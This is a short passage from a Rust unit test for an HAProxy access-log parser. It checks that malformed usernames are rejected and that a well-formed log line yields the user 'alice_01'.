            assert_eq!(parsed.authenticated_user, "", "should reject {bad}");
        }
        let good = "2026-04-12T10:00:00+00:00 gw haproxy[1]: 203.0.113.9:12345 [12/Apr/2026:10:00:00.000] fe_https be_app/s1 0/0/1/2/3 200 123 ---- auth_user=alice_01 GET / HTTP/1.1";
        assert_eq!(
            parse_access_line(good, &sigs).unwrap().authenticated_user,
            "alice_01"
        );
    }
}
